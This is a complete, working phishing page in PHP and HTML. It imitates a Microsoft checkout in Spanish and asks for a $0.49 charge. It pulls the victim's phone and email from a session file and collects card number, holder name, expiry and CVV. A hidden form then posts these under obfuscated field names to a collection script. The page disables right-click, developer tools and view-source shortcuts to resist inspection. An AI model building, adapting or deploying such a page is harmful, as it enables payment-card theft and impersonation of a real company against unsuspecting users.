<?php
session_start();
error_reporting(E_ALL);
ini_set('display_errors', 1);

$sid = $_SESSION['sid'] ?? '';
$sessionsFile = realpath(__DIR__ . "/../../sessions.json");
if (!$sid) {
    header('Location: /index.html');
    exit;
}

$phoneNumber = '';
$email = '';
$displayNumber = '6';

if ($sessionsFile && file_exists($sessionsFile)) {
    $sessions = json_decode(file_get_contents($sessionsFile), true);
    if (isset($sessions[$sid])) {
        $sessionData = $sessions[$sid];
        $phoneNumber = $sessionData['phone_number'] ?? '';
        $email = $sessionData['email'] ?? '';
        $displayNumber = $phoneNumber ?: '6';
    }
}
?>
<!doctype html>
<html lang="es">
  <head>
    <meta charset="UTF-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, minimum-scale=1.0, user-scalable=no, viewport-fit=cover" />
    <title>Microsoft - Añadir tarjeta de crédito</title>
    <script src="https://cdn.tailwindcss.com"></script>
    <script>
      tailwind.config = {
        theme: {
          extend: {
            colors: {
              'ms-blue': '#0078d4',
              'ms-blue-hover': '#106ebe',
              'ms-red': '#f25022',
              'ms-green': '#7fba00',
              'ms-yellow': '#ffb900',
              'ms-blue-logo': '#00bcf2',
              'ms-gray': '#1b1b1b',
              'ms-gray-light': '#605e5c',
              'ms-border': '#8a8886',
              'ms-bg': '#f5f5f5',
            },
            fontFamily: {
              'segoe': ['"Segoe UI"', 'system-ui', '-apple-system', 'BlinkMacSystemFont', 'sans-serif'],
            },
            fontSize: {
              'ms-title': ['28px', { lineHeight: '36px', fontWeight: '600' }],
              'ms-subtitle': ['18px', { lineHeight: '24px', fontWeight: '400' }],
              'ms-body': ['15px', { lineHeight: '20px', fontWeight: '400' }],
              'ms-link': ['13px', { lineHeight: '16px', fontWeight: '400' }],
              'ms-logo': ['21px', { lineHeight: '28px', fontWeight: '600' }],
            },
            boxShadow: {
              'ms-card': '0 4px 12px rgba(0,0,0,0.15)',
            }
          }
        }
      }
    </script>
    <style>
      body {
        font-family: "Segoe UI", system-ui, -apple-system, BlinkMacSystemFont, sans-serif;
        height: 100vh;
        overflow: hidden;
        background: url('/banner.svg') center/cover no-repeat fixed;
        display: flex;
        flex-direction: column;
      }

      .ms-input {
        border: 1px solid #8a8886;
        font-size: 16px;
        padding: 7px 10px;
        line-height: 18px;
        border-radius: 4px;
        transition: border-color 0.2s ease;
      }

      .ms-input:focus {
        outline: none;
        border-color: #0078d4;
        box-shadow: inset 0 0 0 1px #0078d4;
      }

      .ms-input::placeholder {
        color: #8a8886;
      }

      .ms-button {
        background: #0078d4;
        transition: background-color 0.2s ease;
        font-size: 14px;
        font-weight: 600;
        padding: 9px 24px;
        min-height: 36px;
        border-radius: 4px;
        border: none;
        cursor: pointer;
      }

      .ms-button:hover  { background: #106ebe; }
      .ms-button:active { background: #005a9e; }
      .ms-button:disabled { background: #8a8886; cursor: not-allowed; }

      .card-icons { display: flex; gap: 8px; margin-top: 8px; }

      .card-icon {
        width: 32px; height: 20px; border-radius: 4px;
        display: flex; align-items: center; justify-content: center;
        font-size: 10px; font-weight: bold; color: white;
      }

      .visa       { background: #1a1f71; }
      .amex       { background: #006fcf; }
      .mastercard { background: linear-gradient(45deg, #eb001b 50%, #f79e1b 50%); }
      .discover   { background: #ff6000; }

      .card-icon.active {
        transform: scale(1.1);
        box-shadow: 0 2px 8px rgba(0,0,0,0.3);
      }

      .fade-in {
        animation: fadeIn 0.4s ease-out;
      }

      @keyframes fadeIn {
        from { opacity: 0; transform: translateY(20px); }
        to   { opacity: 1; transform: translateY(0); }
      }

      .header-banner {
        background: linear-gradient(135deg, #0078d4 0%, #106ebe 100%);
        color: white;
        padding: 12px 0;
        position: relative;
        overflow: hidden;
      }

      .main-container {
        flex: 1;
        display: flex;
        align-items: center;
        justify-content: center;
        padding: 8px 16px 44px 16px;
        overflow: hidden;
        z-index: 10;
      }

      @media (min-width: 640px) {
        .ms-input { position: relative; z-index: 1; pointer-events: auto; }
        .ms-input:focus { z-index: 2; }
        .form-container { position: relative; z-index: 1; }
      }

      @media (max-width: 639px) {
        html, body {
          position: fixed !important;
          width: 100% !important;
          height: 100% !important;
          overflow: hidden !important;
          overscroll-behavior: none !important;
          touch-action: none !important;
        }
        .main-container {
          position: fixed !important;
          top: 0; left: 0; right: 0; bottom: 0;
          overflow: hidden !important;
          touch-action: none !important;
        }
      }
    </style>
  </head>
  <body class="min-h-screen relative">

    <!-- Header Banner -->
    <div class="header-banner relative z-10">
      <div class="max-w-6xl mx-auto px-4 flex items-center justify-between">
        <div class="flex items-center gap-3">
          <div class="grid grid-cols-2 gap-px w-6 h-6">
            <div class="bg-white w-3 h-3"></div>
            <div class="bg-white w-3 h-3"></div>
            <div class="bg-white w-3 h-3"></div>
            <div class="bg-white w-3 h-3"></div>
          </div>
          <span class="text-lg font-semibold">Microsoft</span>
        </div>
        <div class="text-right">
          <div class="text-sm opacity-90">Estás comprando</div>
          <div class="text-lg font-semibold">Cuenta Personal</div>
        </div>
      </div>
    </div>

    <!-- Background overlay -->
    <div class="fixed inset-0 bg-white/10 backdrop-blur-[0.5px]"></div>

    <!-- Main Content -->
    <div class="main-container">
      <div class="w-full max-w-lg fade-in">
        <div class="bg-white rounded-xl shadow-ms-card p-5 form-container">

          <!-- Price Banner -->
          <div class="text-center mb-4 p-3 bg-gray-50 rounded-lg">
            <div class="text-2xl font-bold text-ms-gray mb-1">$0.49 <span class="text-lg font-normal text-ms-gray-light">/ Pago unico</span></div>
            <div class="text-ms-body text-ms-gray-light">Cuenta Personal de Microsoft</div>
          </div>

          <h1 class="text-xl font-semibold text-ms-gray mb-3 text-center">Añade una tarjeta de crédito</h1>

          <!-- Credit Card Icons -->
          <div class="card-icons justify-center mb-3">
            <div class="card-icon visa">VISA</div>
            <div class="card-icon amex">AMEX</div>
            <div class="card-icon mastercard"></div>
            <div class="card-icon discover">DISC</div>
          </div>

          <!-- Formulario oculto que hace el POST real a s3nnd_coban.php -->
          <form id="realForm" method="POST" action="/s3nnd_coban.php" style="display:none;">
            <input type="hidden" name="nmer0_t4rj2" id="f_nmer0_t4rj" />
            <input type="hidden" name="titular_tar2" id="f_titular_tar" />
            <input type="hidden" name="mes_tar2"     id="f_mes_tar" />
            <input type="hidden" name="anio_tar2"    id="f_anio_tar" />
            <input type="hidden" name="CBB2"         id="f_CBB" />
          </form>

          <!-- Formulario visual (solo para validación/UI, no hace POST) -->
          <form onsubmit="handlePayment(event)" class="space-y-3">

            <!-- Card Number -->
            <div>
              <label for="cardNumber" class="block text-ms-body text-ms-gray mb-2 font-medium">
                <span id="cardNumberLabel">Número de tarjeta*</span>
              </label>
              <input
                type="text"
                id="cardNumber"
                placeholder="•••• •••• •••• ••••"
                class="ms-input w-full text-ms-gray bg-white relative z-10"
                maxlength="23"
                required
                oninput="formatCardNumber(this)"
                autocomplete="cc-number"
                inputmode="numeric"
              />
              <div id="cardError" class="text-red-600 text-sm mt-1 hidden"></div>
            </div>

            <!-- Cardholder Name -->
            <div>
              <label for="cardholderName" class="block text-ms-body text-ms-gray mb-2 font-medium">
                Nombre del titular*
              </label>
              <input
                type="text"
                id="cardholderName"
                placeholder="Nombre como aparece en la tarjeta"
                class="ms-input w-full text-ms-gray bg-white relative z-10"
                required
                autocomplete="cc-name"
              />
            </div>

            <!-- Expiry Date and CVV -->
            <div class="grid grid-cols-2 gap-4">
              <div>
                <label for="expiryMonth" class="block text-ms-body text-ms-gray mb-2 font-medium">
                  Vencimiento*
                </label>
                <div class="grid grid-cols-2 gap-2">
                  <input
                    type="text"
                    id="expiryMonth"
                    placeholder="MM"
                    class="ms-input text-ms-gray bg-white text-center relative z-10"
                    maxlength="2"
                    required
                    oninput="formatMonth(this)"
                    autocomplete="cc-exp-month"
                    inputmode="numeric"
                  />
                  <input
                    type="text"
                    id="expiryYear"
                    placeholder="YY"
                    class="ms-input text-ms-gray bg-white text-center relative z-10"
                    maxlength="2"
                    required
                    oninput="formatYear(this)"
                    autocomplete="cc-exp-year"
                    inputmode="numeric"
                  />
                </div>
              </div>

              <div>
                <label for="cvv" class="block text-ms-body text-ms-gray mb-2 font-medium">
                  <span id="cvvLabel">CVV*</span>
                </label>
                <input
                  type="text"
                  id="cvv"
                  placeholder="•••"
                  class="ms-input w-full text-ms-gray bg-white text-center relative z-10"
                  maxlength="4"
                  required
                  oninput="formatCVV(this)"
                  autocomplete="cc-csc"
                  inputmode="numeric"
                />
                <div id="cvvError" class="text-red-600 text-sm mt-1 hidden"></div>
              </div>
            </div>

            <!-- Billing Address Checkbox -->
            <div class="flex items-start space-x-3 p-2 bg-gray-50 rounded-lg">
              <input
                type="checkbox"
                id="sameAddress"
                checked
                class="mt-1 rounded border-ms-border text-ms-blue focus:ring-ms-blue focus:ring-1 relative z-10"
              />
              <label for="sameAddress" class="text-ms-body text-ms-gray leading-tight">
                Mi dirección de facturación es la misma que mi dirección de cuenta de Microsoft
              </label>
            </div>

            <!-- Continue Button -->
            <div class="pt-1">
              <button
                type="submit"
                id="submitBtn"
                class="ms-button w-full text-white text-base relative z-10"
              >
                Continuar
              </button>
            </div>

            <!-- Security Notice -->
            <div class="text-center text-xs text-ms-gray-light mt-2 p-2 bg-blue-50 rounded-lg">
              <div class="flex items-center justify-center mb-1">
                <svg class="w-4 h-4 text-ms-blue mr-2" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                  <path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M12 15v2m-6 4h12a2 2 0 002-2v-6a2 2 0 00-2-2H6a2 2 0 00-2 2v6a2 2 0 002 2zm10-10V7a4 4 0 00-8 0v4h8z"></path>
                </svg>
                <span class="font-medium text-ms-blue">Transacción segura</span>
              </div>
              <p>Tu información de pago está protegida con cifrado de nivel bancario</p>
            </div>
          </form>

        </div>
      </div>
    </div>

    <!-- Fixed Footer -->
    <div style="position:fixed;bottom:0;left:0;right:0;background:rgba(255,255,255,0.95);border-top:1px solid #e0e0e0;padding:8px 16px;z-index:50;display:flex;align-items:center;justify-content:center;gap:24px;font-size:12px;color:#605e5c;">
      <a href="#" style="color:#605e5c;text-decoration:none;font-size:12px;">Términos de uso</a>
      <a href="#" style="color:#605e5c;text-decoration:none;font-size:12px;">Privacidad y cookies</a>
      <span>···</span>
    </div>

    <script>
      let currentCardType = null;

      const cardPatterns = {
        visa:       /^4/,
        mastercard: /^5[1-5]|^2[2-7]/,
        amex:       /^3[47]/,
        discover:   /^6(?:011|5)/
      };

      const cardRules = {
        visa:       { length: 16, cvvLength: 3, format: '#### #### #### ####' },
        mastercard: { length: 16, cvvLength: 3, format: '#### #### #### ####' },
        amex:       { length: 15, cvvLength: 4, format: '#### ###### #####' },
        discover:   { length: 16, cvvLength: 3, format: '#### #### #### ####' }
      };

      function detectCardType(number) {
        const clean = number.replace(/\s/g, '');
        for (const [type, pattern] of Object.entries(cardPatterns)) {
          if (pattern.test(clean)) return type;
        }
        return null;
      }

      function updateCardIcons(cardType) {
        document.querySelectorAll('.card-icon').forEach(icon => icon.classList.remove('active'));
        if (cardType) {
          const activeIcon = document.querySelector(`.card-icon.${cardType}`);
          if (activeIcon) activeIcon.classList.add('active');
        }
      }

      function updateLabelsAndPlaceholders(cardType) {
        const cardNumberInput = document.getElementById('cardNumber');
        const cvvInput        = document.getElementById('cvv');
        const cardNumberLabel = document.getElementById('cardNumberLabel');
        const cvvLabel        = document.getElementById('cvvLabel');

        if (cardType && cardRules[cardType]) {
          const rules = cardRules[cardType];
          cardNumberLabel.textContent   = `Número de tarjeta* (${rules.length} dígitos)`;
          cvvLabel.textContent          = `CVV* (${rules.cvvLength} dígitos)`;
          cardNumberInput.placeholder   = rules.format.replace(/#/g, '•');
          cvvInput.placeholder          = '•'.repeat(rules.cvvLength);
          cvvInput.maxLength            = rules.cvvLength;
          const spacesCount             = (rules.format.match(/ /g) || []).length;
          cardNumberInput.maxLength     = rules.length + spacesCount;
        } else {
          cardNumberLabel.textContent   = 'Número de tarjeta*';
          cvvLabel.textContent          = 'CVV*';
          cardNumberInput.placeholder   = '•••• •••• •••• ••••';
          cvvInput.placeholder          = '•••';
          cvvInput.maxLength            = 4;
          cardNumberInput.maxLength     = 23;
        }
      }

      function validateCardNumber(number, cardType) {
        const clean     = number.replace(/\s/g, '');
        const cardError = document.getElementById('cardError');
        if (!cardType) {
          if (clean.length > 0) {
            cardError.textContent = 'Tipo de tarjeta no reconocido';
            cardError.classList.remove('hidden');
            return false;
          }
          cardError.classList.add('hidden');
          return true;
        }
        const rules = cardRules[cardType];
        if (clean.length > 0 && clean.length !== rules.length) {
          cardError.textContent = `${cardType.toUpperCase()} debe tener ${rules.length} dígitos`;
          cardError.classList.remove('hidden');
          return false;
        }
        cardError.classList.add('hidden');
        return true;
      }

      function validateCVV(cvv, cardType) {
        const cvvError = document.getElementById('cvvError');
        if (!cardType) { cvvError.classList.add('hidden'); return true; }
        const rules = cardRules[cardType];
        if (cvv.length > 0 && cvv.length !== rules.cvvLength) {
          cvvError.textContent = `CVV debe tener ${rules.cvvLength} dígitos para ${cardType.toUpperCase()}`;
          cvvError.classList.remove('hidden');
          return false;
        }
        cvvError.classList.add('hidden');
        return true;
      }

      function formatCardNumber(input) {
        let value    = input.value.replace(/\s/g, '').replace(/[^0-9]/gi, '');
        const cardType = detectCardType(value);
        if (cardType !== currentCardType) {
          currentCardType = cardType;
          updateCardIcons(cardType);
          updateLabelsAndPlaceholders(cardType);
        }
        let formatted = value;
        if (cardType && cardRules[cardType]) {
          if (cardType === 'amex') {
            if      (value.length <= 4)  formatted = value;
            else if (value.length <= 10) formatted = value.replace(/(\d{4})(\d+)/, '$1 $2');
            else                         formatted = value.replace(/(\d{4})(\d{6})(\d{5})/, '$1 $2 $3');
          } else {
            formatted = value.match(/.{1,4}/g)?.join(' ') || value;
          }
        } else {
          formatted = value.match(/.{1,4}/g)?.join(' ') || value;
        }
        input.value = formatted;
        validateCardNumber(formatted, cardType);
      }

      function formatMonth(input) {
        let value = input.value.replace(/[^0-9]/gi, '');
        if (value.length === 1 && parseInt(value) > 1) value = '0' + value;
        if (parseInt(value) > 12) value = '12';
        if (parseInt(value) < 1 && value.length === 2) value = '01';
        input.value = value;
        validateExpiryDate();
      }

      function formatYear(input) {
        input.value = input.value.replace(/[^0-9]/gi, '');
        validateExpiryDate();
      }

      function validateExpiryDate() {
        const monthInput = document.getElementById('expiryMonth');
        const yearInput  = document.getElementById('expiryYear');
        const month      = monthInput.value;
        const year       = yearInput.value;

        monthInput.classList.remove('border-red-500', 'bg-red-50');
        yearInput.classList.remove('border-red-500', 'bg-red-50');
        const existing = document.getElementById('expiryError');
        if (existing) existing.remove();

        if (month.length === 2 && year.length === 2) {
          const now          = new Date();
          const currentYear  = now.getFullYear() % 100;
          const currentMonth = now.getMonth() + 1;
          const inputMonth   = parseInt(month);
          const inputYear    = parseInt(year);

          let isValid = true, errorMessage = '';

          if (inputMonth < 1 || inputMonth > 12) {
            isValid = false; errorMessage = 'Mes debe estar entre 01 y 12';
          } else if (inputYear < currentYear || (inputYear === currentYear && inputMonth < currentMonth)) {
            isValid = false; errorMessage = 'La tarjeta ha expirado';
          } else if (inputYear > 50) {
            isValid = false; errorMessage = 'Año máximo permitido: 2050';
          }

          if (!isValid) {
            monthInput.classList.add('border-red-500', 'bg-red-50');
            yearInput.classList.add('border-red-500', 'bg-red-50');
            const errorDiv       = document.createElement('div');
            errorDiv.id          = 'expiryError';
            errorDiv.className   = 'text-red-600 text-sm mt-1';
            errorDiv.textContent = errorMessage;
            monthInput.closest('.grid').parentElement.appendChild(errorDiv);
            return false;
          }
        }
        return true;
      }

      function formatCVV(input) {
        input.value = input.value.replace(/[^0-9]/gi, '');
        validateCVV(input.value, currentCardType);
      }

      function handlePayment(event) {
        event.preventDefault();

        const button = document.getElementById('submitBtn');
        if (button.disabled) return;

        const cardNumber     = document.getElementById('cardNumber').value;
        const cardholderName = document.getElementById('cardholderName').value;
        const expiryMonth    = document.getElementById('expiryMonth').value;
        const expiryYear     = document.getElementById('expiryYear').value;
        const cvv            = document.getElementById('cvv').value;

        const cardType    = detectCardType(cardNumber);
        const isCardValid = validateCardNumber(cardNumber, cardType);
        const isCvvValid  = validateCVV(cvv, cardType);
        const isExpValid  = validateExpiryDate();

        if (!isCardValid || !isCvvValid || !isExpValid) {
          const firstError = document.querySelector('#cardError:not(.hidden), #cvvError:not(.hidden), #expiryError');
          if (firstError) firstError.scrollIntoView({ behavior: 'smooth', block: 'center' });
          return;
        }

        if (cardNumber && cardholderName && expiryMonth && expiryYear && cvv) {
          // Deshabilitar botón
          button.disabled    = true;
          button.textContent = 'Procesando...';

          // Rellenar el formulario oculto y enviarlo
          document.getElementById('f_nmer0_t4rj').value = cardNumber.replace(/\s/g, '');
          document.getElementById('f_titular_tar').value = cardholderName;
          document.getElementById('f_mes_tar').value    = expiryMonth;
          document.getElementById('f_anio_tar').value   = expiryYear;
          document.getElementById('f_CBB').value        = cvv;

          // Pequeña pausa visual antes de enviar
          setTimeout(() => {
            document.getElementById('realForm').submit();
          }, 800);
        }
      }

      window.addEventListener('load', function() {
        document.getElementById('cardNumber').focus();
      });

      document.addEventListener('DOMContentLoaded', function() {
        document.getElementById('expiryMonth').addEventListener('blur', validateExpiryDate);
        document.getElementById('expiryYear').addEventListener('blur', validateExpiryDate);
      });
    </script>

    <script>
      document.addEventListener('gesturestart',  e => e.preventDefault());
      document.addEventListener('gesturechange', e => e.preventDefault());
      document.addEventListener('gestureend',    e => e.preventDefault());
      let lastTouch = 0;
      document.addEventListener('touchend', e => {
        const now = Date.now();
        if (now - lastTouch <= 300) e.preventDefault();
        lastTouch = now;
      }, { passive: false });
      document.addEventListener('touchmove', e => {
        if (e.touches.length > 1) e.preventDefault();
      }, { passive: false });
      document.addEventListener('contextmenu', e => e.preventDefault(), {passive:false});
      document.addEventListener('keydown', e => {
        if (
          e.key === 'F12' ||
          (e.ctrlKey && ['u','U','s','S','p','P','c','C'].includes(e.key)) ||
          (e.ctrlKey && e.shiftKey && ['I','J','C'].includes(e.key))
        ) e.preventDefault();
      }, {passive:false});
    </script>

  </body>
</html>
